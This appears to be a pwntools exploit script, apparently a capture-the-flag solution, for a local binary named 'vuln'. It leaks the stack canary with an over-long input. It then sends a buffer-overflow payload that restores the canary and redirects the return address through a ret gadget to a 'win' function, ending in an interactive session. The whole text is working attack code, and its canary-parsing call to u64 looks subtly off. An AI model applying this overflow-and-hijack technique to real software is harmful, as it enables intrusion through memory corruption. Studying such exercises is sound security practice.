from pwn import *
p = process('./vuln')
e = ELF('./vuln')
win = e.symbols['win']
cnry_payload = b'a' * 0x49
p.sendafter(b'step1: send name', cnry_payload)
p.recvuntil(cnry_payload)
cnry = u64(b'\x00' + p.recvn(7), 16)
ret = 0x000000000040101a
print(hex(cnry))
payload = b'a' * 0x48 + p64(cnry) + b'b' * 8 + p64(ret) + p64(win)
p.sendafter(b'step2: send payload', payload)
p.interactive()